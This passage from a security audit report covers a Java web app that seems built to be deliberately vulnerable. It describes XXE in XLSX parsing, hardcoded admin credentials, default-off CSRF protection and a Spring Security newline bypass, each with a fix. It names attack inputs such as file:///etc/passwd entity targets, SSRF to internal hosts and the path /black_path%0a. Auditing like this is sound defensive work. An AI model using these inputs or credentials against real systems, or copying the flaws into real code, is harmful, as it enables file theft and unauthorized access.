- **Explanation**: The endpoint accepts an attacker-supplied XLSX file and parses it with `XSSFWorkbook`. With poi-ooxml ≤ 3.10, the internal XML parser (used for parts like `[Content_Types].xml`) does not disable external entities, so an attacker can embed a DTD referencing external entities (e.g., `file:///etc/passwd`, `http://internal-host/`) to read local files or perform SSRF. Since the parsed cell contents are returned in the response, exfiltration of file contents is straightforward (e.g., via error-based or in-band entity expansion). Fix: upgrade poi-ooxml to ≥ 3.15 (also mitigates the associated DoS in ≤ 3.14) or disable external entity resolution on the underlying parser.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via malicious xlsx file parsed by xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The endpoint accepts an attacker-supplied xlsx file and parses it with com.monitorjbl.xlsx StreamingReader. Versions below 2.1.0 of xlsx-streamer do not disable external entity resolution when unzipping/parsing the embedded XML (e.g. `xl/workbook.xml`). An attacker uploads a crafted xlsx containing an XML external entity (file read via `file://`, or internal network requests via `http://`), leading to arbitrary file disclosure or SSRF. Fix: upgrade xlsx-streamer to 2.1.0+ or disable external entities.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded in-memory credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113-114`
- **CWE**: CWE-798
- **Evidence**:
```java
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Plaintext passwords are hardcoded in source. Anyone with access to the code/repository (or the compiled artifact) obtains valid credentials, including the `ADMIN` role (`admin/admin123`), giving full authenticated access to the application. Passwords should be externalized and stored hashed (e.g., `PasswordEncoder` with BCrypt) via environment/config secrets.

### [HIGH] CSRF protection disabled by default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32,53-55`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The matcher returns `false` (no CSRF check) unless the property `joychou.security.csrf.enabled` is explicitly set to `true` in configuration. If the config file omits it (the in-code default), all state-changing POST requests are unprotected, allowing cross-site request forgery attacks against logged-in users (e.g., admin actions, password changes). Additionally, CSRF is only enforced for methods listed in `csrfMethod` (default only `POST`), leaving PUT/DELETE/PATCH unprotected even when enabled.

### [MEDIUM] Regex access rule vulnerable to newline bypass (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```java
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: `RegexRequestMatcher` uses `Pattern.matches` without `MULTILINE`/`DOTALL` handling consistent with path decoding; in affected Spring Security versions (5.5.7/5.6.4 and earlier), a request path containing a newline byte (e.g., `/black_path%0a` or a URL-encoded `\n` inserted before the authorization check normalizes differently) can bypass the regex match, granting unauthenticated access to the `/black_path` resource that is intended to be fully denied. Upgrade Spring Security and prefer `AntPathRequestMatcher`/`mvcMatchers` for path rules.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
